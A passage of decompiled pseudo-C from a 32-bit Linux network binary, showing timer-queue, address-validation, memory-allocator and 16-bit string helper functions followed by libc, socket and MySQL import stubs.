  int iVar1;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined4 local_78;
  
  iVar1 = parse_ipv4_addr(param_1,&local_84);
  if (iVar1 == 0) {
    if (*param_3 < 0x10) {
      local_88 = 0xffffffff;
    }
    else {
      *param_2 = local_84;
      param_2[1] = local_80;
      param_2[2] = local_7c;
      param_2[3] = local_78;
      local_88 = 0;
    }
  }
  else {
    local_88 = 0xffffffff;
  }
  return local_88;
}



/* FUNCTION is_valid_addr @ 0805a03e */

undefined4 is_valid_addr(short *param_1,uint param_2)

{
  undefined4 local_8;
  
  if (*param_1 == 2) {
    if ((param_2 == 0) || (0xf < param_2)) {
      local_8 = 1;
    }
    else {
      logfail(0,"is_valid_addr","sockaddr.c",0xb4);
      local_8 = 0;
    }
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION is_multicast_addr @ 0805a0a2 */

undefined4 is_multicast_addr(short *param_1,undefined4 param_2)

{
  int iVar1;
  undefined4 local_c;
  undefined4 local_8;
  
  iVar1 = is_valid_addr(param_1,param_2);
  if (iVar1 == 0) {
    local_c = 0xffffffff;
  }
  else if (*param_1 == 2) {
    if (((*(uint *)(param_1 + 2) & 0xff) < 0xe0) || (0xef < (*(uint *)(param_1 + 2) & 0xff))) {
      local_8 = 0;
    }
    else {
      local_8 = 1;
    }
    local_c = local_8;
  }
  else {
    local_c = 0;
  }
  return local_c;
}



/* FUNCTION tvcmp @ 0805a11c */

undefined4 tvcmp(int param_1,int param_2,int param_3,int param_4)

{
  undefined4 local_8;
  
  if (param_3 < param_1) {
    local_8 = 1;
  }
  else if (param_1 < param_3) {
    local_8 = 0xffffffff;
  }
  else if (param_4 < param_2) {
    local_8 = 1;
  }
  else if (param_2 < param_4) {
    local_8 = 0xffffffff;
  }
  else {
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION tvsub @ 0805a17a */

void tvsub(int param_1,int param_2,int param_3,int param_4,int *param_5)

{
  param_5[1] = param_2 - param_4;
  if (param_5[1] < 0) {
    param_5[1] = param_5[1] + 1000000;
    param_1 = param_1 + -1;
  }
  *param_5 = param_1 - param_3;
  return;
}



/* FUNCTION insert_timer @ 0805a1bf */

undefined4 insert_timer(int param_1)

{
  int iVar1;
  int local_8;
  
  if ((timer_list == 0) ||
     (iVar1 = tvcmp(*(undefined4 *)(param_1 + 4),*(undefined4 *)(param_1 + 8),
                    *(undefined4 *)(timer_list + 4),*(undefined4 *)(timer_list + 8)), iVar1 < 1)) {
    *(int *)(param_1 + 0x10) = timer_list;
    timer_list = param_1;
    return 0;
  }
  local_8 = timer_list;
  while ((*(int *)(local_8 + 0x10) != 0 &&
         (iVar1 = tvcmp(*(undefined4 *)(param_1 + 4),*(undefined4 *)(param_1 + 8),
                        *(undefined4 *)(*(int *)(local_8 + 0x10) + 4),
                        *(undefined4 *)(*(int *)(local_8 + 0x10) + 8)), 0 < iVar1))) {
    local_8 = *(int *)(local_8 + 0x10);
  }
  *(undefined4 *)(param_1 + 0x10) = *(undefined4 *)(local_8 + 0x10);
  *(int *)(local_8 + 0x10) = param_1;
  return 0;
}



/* FUNCTION remove_timer @ 0805a281 */

undefined4 remove_timer(int param_1)

{
  int *local_c;
  int *local_8;
  
  local_8 = (int *)0x0;
  local_c = timer_list;
  while( true ) {
    if (local_c == (int *)0x0) {
      return 0xffffffff;
    }
    if (*local_c == param_1) break;
    local_8 = local_c;
    local_c = (int *)local_c[4];
  }
  if (local_8 == (int *)0x0) {
    timer_list = (int *)local_c[4];
  }
  else {
    local_8[4] = local_c[4];
  }
  free(local_c);
  return 0;
}



/* FUNCTION add_timer @ 0805a2f6 */

void add_timer(undefined4 *param_1)

{
  timeval local_14;
  uint local_c;
  int local_8;
  
  gettimeofday(&local_14,(__timezone_ptr_t)0x0);
  if ((1000000 < local_14.tv_usec) || (local_14.tv_usec < 0)) {
    local_14.tv_usec = 0;
  }
  local_c = *(uint *)*param_1 / 1000;
  local_8 = (*(uint *)*param_1 % 1000) * 1000;
  local_14.tv_usec = local_14.tv_usec + local_8;
  if (1000000 < local_14.tv_usec) {
    local_14.tv_usec = local_14.tv_usec + -1000000;
    local_c = local_c + 1;
  }
  local_14.tv_sec = local_14.tv_sec + local_c;
  param_1[1] = local_14.tv_sec;
  param_1[2] = local_14.tv_usec;
  insert_timer(param_1);
  return;
}



/* FUNCTION timer_check_timeout @ 0805a3bc */

int timer_check_timeout(void)

{
  int *piVar1;
  int *piVar2;
  int *__ptr;
  int iVar3;
  int local_2c;
  timeval local_1c;
  int *local_10;
  int local_c;
  
  gettimeofday(&local_1c,(__timezone_ptr_t)0x0);
  if ((1000000 < local_1c.tv_usec) || (local_1c.tv_usec < 0)) {
    local_1c.tv_usec = 0;
  }
  while (timer_list != (int *)0x0) {
    iVar3 = tvcmp(local_1c.tv_sec,local_1c.tv_usec,timer_list[1],timer_list[2]);
    __ptr = timer_list;
    if (iVar3 < 0) break;
    local_10 = timer_list;
    local_c = *timer_list;
    piVar1 = timer_list + 3;
    piVar2 = timer_list + 3;
    timer_list = (int *)timer_list[4];
    *piVar2 = *piVar1 + -1;
    if (__ptr[3] == 0) {
      free(__ptr);
    }
    else {
      add_timer(__ptr);
    }
    (**(code **)(local_c + 8))(*(undefined4 *)(local_c + 4));
  }
  if (timer_list == (int *)0x0) {
    local_2c = -1;
  }
  else {
    tvsub(timer_list[1],timer_list[2],local_1c.tv_sec,local_1c.tv_usec,&local_1c);
    local_2c = local_1c.tv_sec * 1000 + local_1c.tv_usec / 1000;
  }
  return local_2c;
}



/* FUNCTION _create_timer @ 0805a4fd */

undefined4 *
_create_timer(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 *local_18;
  
  local_18 = malloc(0x10);
  if (local_18 == (undefined4 *)0x0) {
    local_18 = (undefined4 *)0x0;
  }
  else {
    *local_18 = param_1;
    local_18[1] = param_2;
    local_18[2] = param_3;
    local_18[3] = param_4;
  }
  return local_18;
}



/* FUNCTION destroy_timer @ 0805a54f */

void destroy_timer(void *param_1)

{
  remove_timer(param_1);
  free(param_1);
  return;
}



/* FUNCTION start_timer @ 0805a56d */

undefined4 start_timer(undefined4 param_1,undefined4 param_2)

{
  undefined4 *puVar1;
  undefined4 local_18;
  
  remove_timer(param_1);
  puVar1 = malloc(0x14);
  if (puVar1 == (undefined4 *)0x0) {
    local_18 = 0xffffffff;
  }
  else {
    *puVar1 = param_1;
    puVar1[3] = param_2;
    local_18 = add_timer(puVar1);
  }
  return local_18;
}



/* FUNCTION stop_timer @ 0805a5c0 */

void stop_timer(undefined4 param_1)

{
  remove_timer(param_1);
  return;
}



/* FUNCTION single_shot_call_back @ 0805a5d3 */

void single_shot_call_back(undefined4 *param_1)

{
  (*(code *)param_1[1])(*param_1);
  destroy_timer(param_1[2]);
  free(param_1);
  return;
}



/* FUNCTION single_shot @ 0805a60e */

void single_shot(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  puVar1 = malloc(0xc);
  uVar2 = _create_timer(param_1,param_2,param_3,"call_back");
  *puVar1 = param_2;
  puVar1[1] = param_3;
  puVar1[2] = uVar2;
  start_timer(uVar2,1);
  return;
}



/* FUNCTION sigalarm_handler @ 0805a67a */

void sigalarm_handler(void)

{
  if (itimer_handler != (code *)0x0) {
    (*itimer_handler)(itimer_handler_ctxt);
  }
  signal(0xe,sigalarm_handler);
  return;
}



/* FUNCTION register_itimer @ 0805a6af */

undefined4 register_itimer(undefined4 param_1,undefined4 param_2)

{
  itimer_handler_ctxt = param_1;
  itimer_handler = param_2;
  signal(0xe,sigalarm_handler);
  return 0;
}



/* FUNCTION start_itimer @ 0805a6e0 */

void start_itimer(int param_1,int param_2)

{
  itimerval local_14;
  
  local_14.it_interval.tv_sec = param_2 / 1000;
  local_14.it_interval.tv_usec = param_2 * 1000;
  local_14.it_value.tv_sec = param_1 / 1000;
  local_14.it_value.tv_usec = param_1 * 1000;
  signal(0xe,sigalarm_handler);
  setitimer(ITIMER_REAL,&local_14,(itimerval *)0x0);
  return;
}



/* FUNCTION stop_itimer @ 0805a76f */

void stop_itimer(void)

{
  itimerval local_14;
  
  local_14.it_interval.tv_sec = 0;
  local_14.it_interval.tv_usec = 0;
  local_14.it_value.tv_sec = 0;
  local_14.it_value.tv_usec = 0;
  setitimer(ITIMER_REAL,&local_14,(itimerval *)0x0);
  return;
}



/* FUNCTION get_gate_addr @ 0805a7b0 */

undefined4 get_gate_addr(void)

{
  undefined4 local_c;
  
  return local_c;
}



/* FUNCTION type_create @ 0805a7bc */

undefined1 * type_create(int param_1,undefined1 param_2)

{
  int iVar1;
  undefined1 *puVar2;
  undefined1 *local_1c;
  undefined1 *local_10;
  
  local_10 = malloc(*(size_t *)(param_1 + 4));
  if (local_10 == (undefined1 *)0x0) {
    local_1c = (undefined1 *)0x0;
  }
  else {
    if (*(int *)(param_1 + 8) == 0) {
      puVar2 = local_10;
      for (iVar1 = *(int *)(param_1 + 4); iVar1 != 0; iVar1 = iVar1 + -1) {
        *puVar2 = 0;
        puVar2 = puVar2 + 1;
      }
    }
    else {
      iVar1 = (**(code **)(param_1 + 8))(local_10,&param_2);
      if (iVar1 < 0) {
        free(local_10);
        local_10 = (undefined1 *)0x0;
      }
    }
    local_1c = local_10;
  }
  return local_1c;
}



/* FUNCTION type_free @ 0805a84c */

void type_free(int param_1,void *param_2)

{
  if (*(int *)(param_1 + 0xc) != 0) {
    (**(code **)(param_1 + 0xc))(param_2);
  }
  free(param_2);
  return;
}



/* FUNCTION type_copy @ 0805a87d */

undefined4 type_copy(int param_1,undefined1 *param_2,undefined1 *param_3)

{
  int iVar1;
  undefined4 local_20;
  
  if (*(int *)(param_1 + 0x10) == 0) {
    for (iVar1 = *(int *)(param_1 + 4); iVar1 != 0; iVar1 = iVar1 + -1) {
      *param_2 = *param_3;
      param_3 = param_3 + 1;
      param_2 = param_2 + 1;
    }
    local_20 = *(undefined4 *)(param_1 + 4);
  }
  else {
    local_20 = (**(code **)(param_1 + 0x10))(param_2,param_3);
  }
  return local_20;
}



/* FUNCTION type_clone @ 0805a8d5 */

void * type_clone(int param_1,undefined4 param_2)

{
  int iVar1;
  void *local_18;
  void *local_8;
  
  local_8 = malloc(*(size_t *)(param_1 + 4));
  if (local_8 == (void *)0x0) {
    local_18 = (void *)0x0;
  }
  else {
    iVar1 = type_copy(param_1,local_8,param_2);
    if (iVar1 < 0) {
      free(local_8);
      local_8 = (void *)0x0;
    }
    local_18 = local_8;
  }
  return local_18;
}



/* FUNCTION strlen16bit @ 0805a938 */

int strlen16bit(short *param_1)

{
  short sVar1;
  int local_8;
  
  local_8 = 0;
  while (sVar1 = *param_1, param_1 = param_1 + 1, sVar1 != 0) {
    local_8 = local_8 + 1;
  }
  return local_8;
}



/* FUNCTION strcpy16bit @ 0805a964 */

short * strcpy16bit(short *param_1,short *param_2)

{
  short *local_8;
  
  local_8 = param_1;
  for (; *param_2 != 0; param_2 = param_2 + 1) {
    *local_8 = *param_2;
    local_8 = local_8 + 1;
  }
  *local_8 = 0;
  return param_1;
}



/* FUNCTION strcmp16bit @ 0805a99e */

int strcmp16bit(ushort *param_1,ushort *param_2)

{
  for (; ((*param_1 != 0 && (*param_2 != 0)) && (*param_1 == *param_2)); param_1 = param_1 + 1) {
    param_2 = param_2 + 1;
  }
  return (uint)*param_1 - (uint)*param_2;
}



/* FUNCTION strdup16bit @ 0805a9ec */

void * strdup16bit(undefined4 param_1)

{
  int iVar1;
  void *local_18;
  
  iVar1 = strlen16bit(param_1);
  local_18 = malloc(iVar1 * 2 + 2);
  if (local_18 == (void *)0x0) {
    local_18 = (void *)0x0;
  }
  else {
    strcpy16bit(local_18,param_1);
  }
  return local_18;
}



/* FUNCTION strto16bit @ 0805aa3f */

int strto16bit(short *param_1,char *param_2)

{
  int local_8;
  
  local_8 = 0;
  for (; *param_2 != '\0'; param_2 = param_2 + 1) {
    *param_1 = (short)*param_2;
    param_1 = param_1 + 1;
    local_8 = local_8 + 1;
  }
  *param_1 = 0;
  return local_8;
}



/* FUNCTION qnstrcmp @ 0805aa81 */

int qnstrcmp(char *param_1,uint param_2,char *param_3,uint param_4)

{
  int iVar1;
  int local_8;
  
  if (param_2 == param_4) {
    if (param_2 == 0) {
      local_8 = -1;
    }
    else {
      if ((*param_1 == *param_3) && (param_1[param_2 - 1] == param_3[param_2 - 1])) {
        if (param_2 < 3) {
          return 0;
        }
        if (param_1[param_2 >> 1] == param_3[param_2 >> 1]) {
          iVar1 = strncmp(param_1 + 1,param_3 + 1,param_2 - 2);
          return iVar1;
        }
      }
      local_8 = -1;
    }
  }
  else {
    local_8 = param_2 - param_4;
  }
  return local_8;
}



/* FUNCTION memblk_alloc @ 0805ab43 */

undefined4 * memblk_alloc(undefined4 *param_1,int param_2)

{
  uint uVar1;
  size_t __size;
  size_t sVar2;
  undefined4 *puVar3;
  undefined4 *local_20;
  undefined4 *local_18;
  undefined4 *local_14;
  
  if (param_1 == (undefined4 *)0x0) {
    local_20 = (undefined4 *)0x0;
  }
  else {
    local_18 = (undefined4 *)*param_1;
    uVar1 = param_2 + 3U & 0xfffffffc;
    if (0xfff8 < uVar1) {
      dlog(0,"memblk_alloc","utils.c",0x6d,"requested block size exceeds the maximun limit(%d): %d",
           0xfff8,uVar1);
                    /* WARNING: Subroutine does not return */
      abort();
    }
    for (; (local_18 != (undefined4 *)0x0 && ((uint)local_18[2] < uVar1));
        local_18 = (undefined4 *)*local_18) {
    }
    if (local_18 == (undefined4 *)0x0) {
      __size = calc_blksize(uVar1 + 8);
      local_14 = malloc(__size);
      if (local_14 == (undefined4 *)0x0) {
        return (undefined4 *)0x0;
      }
      puVar3 = local_14;
      for (sVar2 = __size; sVar2 != 0; sVar2 = sVar2 - 1) {
        *(undefined1 *)puVar3 = 0;
        puVar3 = (undefined4 *)((int)puVar3 + 1);
      }
      *local_14 = *param_1;
      *param_1 = local_14;
      local_14[1] = __size - 8;
      local_14[2] = local_14[1] - uVar1;
      local_14 = local_14 + 3;
    }
    else {
      local_14 = (undefined4 *)((int)local_18 + (local_18[1] - local_18[2]) + 0xc);
      local_18[2] = local_18[2] - uVar1;
    }
    local_20 = local_14;
  }
  return local_20;
}



/* FUNCTION calc_blksize @ 0805ac92 */

int calc_blksize(uint param_1)

{
  byte bVar1;
  
  bVar1 = 0xc;
  for (param_1 = param_1 >> 0xc; param_1 != 0; param_1 = param_1 >> 1) {
    bVar1 = bVar1 + 1;
  }
  return 1 << (bVar1 & 0x1f);
}



/* FUNCTION memblk_free @ 0805acc0 */

void memblk_free(undefined4 *param_1)

{
  undefined4 *puVar1;
  undefined4 *local_10;
  
  local_10 = (undefined4 *)*param_1;
  *param_1 = 0;
  while (local_10 != (undefined4 *)0x0) {
    puVar1 = (undefined4 *)*local_10;
    free(local_10);
    local_10 = puVar1;
  }
  return;
}



/* FUNCTION r5_hash @ 0805ad10 */

int r5_hash(char *param_1,int param_2)

{
  int local_8;
  
  local_8 = 0;
  while ((*param_1 != '\0' && (param_2 = param_2 + -1, param_2 != -1))) {
    local_8 = (local_8 + *param_1 * 0x10 + (int)(*param_1 >> 4)) * 0xb;
    param_1 = param_1 + 1;
  }
  return local_8;
}



/* FUNCTION __libc_csu_fini @ 0805ad70 */

void __libc_csu_fini(void)

{
  return;
}



/* FUNCTION __libc_csu_init @ 0805ad80 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */
/* WARNING: Removing unreachable block (ram,0x0805adb6) */
/* WARNING: Removing unreachable block (ram,0x0805adc0) */

void __libc_csu_init(void)

{
  EVP_PKEY_CTX *in_stack_ffffffd4;
  
  _init(in_stack_ffffffd4);
  return;
}



/* FUNCTION __i686.get_pc_thunk.bx @ 0805ade9 */

/* WARNING: This is an inlined function */

void __i686_get_pc_thunk_bx(void)

{
  return;
}



/* FUNCTION atexit @ 0805adf0 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

int atexit(__func *__func)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = 0;
  if (PTR___dso_handle_080600f0 != (undefined *)0x0) {
    uVar1 = *(undefined4 *)PTR___dso_handle_080600f0;
  }
  iVar2 = __cxa_atexit(__func,0,uVar1);
  return iVar2;
}



/* FUNCTION fstat @ 0805ae30 */

/* WARNING: Function: __i686.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

int fstat(int __fd,stat *__buf)

{
  int iVar1;
  
  iVar1 = __fxstat(3,__fd,__buf);
  return iVar1;
}



/* FUNCTION __do_global_ctors_aux @ 0805ae70 */

void __do_global_ctors_aux(void)

{
  code *pcVar1;
  undefined4 *puVar2;
  
  puVar2 = &__CTOR_LIST__;
  pcVar1 = __CTOR_LIST__;
  while (pcVar1 != (code *)0xffffffff) {
    puVar2 = puVar2 + -1;
    (*pcVar1)();
    pcVar1 = (code *)*puVar2;
  }
  return;
}



/* FUNCTION _fini @ 0805ae98 */

void _fini(void)

{
  __do_global_dtors_aux();
  return;
}



/* FUNCTION abort @ 08066000 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void abort(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* abort@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __errno_location @ 08066004 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int * __errno_location(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __errno_location@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION inet_ntop @ 08066008 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * inet_ntop(int __af,void *__cp,char *__buf,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* inet_ntop@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sprintf @ 0806600c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sprintf(char *__s,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_options @ 08066010 */

/* WARNING: Control flow encountered bad instruction data */

void mysql_options(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_options@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION srand @ 08066014 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srand(uint __seed)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* srand@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION open @ 08066018 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int open(char *__file,int __oflag,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* open@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION connect @ 0806601c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* connect@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mmap @ 08066020 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * mmap(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off_t __offset)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mmap@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getpid @ 08066024 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t getpid(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getpid@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strerror @ 08066028 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strerror(int __errnum)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strerror@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getsockname @ 0806602c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getsockname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __cxa_atexit @ 08066030 */

/* WARNING: Control flow encountered bad instruction data */

void __cxa_atexit(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __cxa_atexit@@GLIBC_2.1.3 */
  halt_baddata();
}



/* FUNCTION random @ 08066034 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long random(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* random@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_query @ 08066038 */

/* WARNING: Control flow encountered bad instruction data */

void mysql_query(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_query@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION signal @ 0806603c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* signal@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __gmon_start__ @ 08066040 */

/* WARNING: Control flow encountered bad instruction data */

void __gmon_start__(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}



/* FUNCTION realloc @ 08066048 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * realloc(void *__ptr,size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* realloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION localtime @ 0806604c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

tm * localtime(time_t *__timer)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* localtime@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strchr @ 08066050 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strchr(char *__s,int __c)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strchr@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION vsnprintf @ 08066054 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* vsnprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getenv @ 08066058 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * getenv(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getenv@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION calloc @ 0806605c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * calloc(size_t __nmemb,size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* calloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION system @ 08066060 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int system(char *__command)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* system@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strncpy @ 08066064 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strncpy(char *__dest,char *__src,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strncpy@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION write @ 08066068 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t write(int __fd,void *__buf,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* write@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sendto @ 0806606c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sendto@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION listen @ 08066070 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int listen(int __fd,int __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* listen@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_store_result @ 08066074 */

/* WARNING: Control flow encountered bad instruction data */

void mysql_store_result(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_store_result@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION sendmsg @ 08066078 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendmsg(int __fd,msghdr *__message,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sendmsg@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fgets @ 0806607c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * fgets(char *__s,int __n,FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fgets@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION memset @ 08066080 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memset(void *__s,int __c,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* memset@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setitimer @ 08066084 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setitimer(__itimer_which_t __which,itimerval *__new,itimerval *__old)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setitimer@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mysql_num_rows @ 08066088 */

/* WARNING: Control flow encountered bad instruction data */

void mysql_num_rows(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mysql_num_rows@@libmysqlclient_14 */
  halt_baddata();
}



/* FUNCTION __libc_start_main @ 0806608c */

/* WARNING: Control flow encountered bad instruction data */

void __libc_start_main(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __libc_start_main@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION htons @ 08066090 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t htons(uint16_t __hostshort)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* htons@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION read @ 08066094 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* read@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION perror @ 08066098 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void perror(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* perror@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gettimeofday @ 0806609c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gettimeofday(timeval *__tv,__timezone_ptr_t __tz)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gettimeofday@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strtol @ 080660a0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long strtol(char *__nptr,char **__endptr,int __base)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strtol@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION free @ 080660a4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void free(void *__ptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* free@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION ioctl @ 080660a8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int ioctl(int __fd,ulong __request,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* ioctl@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION socket @ 080660ac */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int socket(int __domain,int __type,int __protocol)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* socket@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __ctype_b_loc @ 080660b0 */

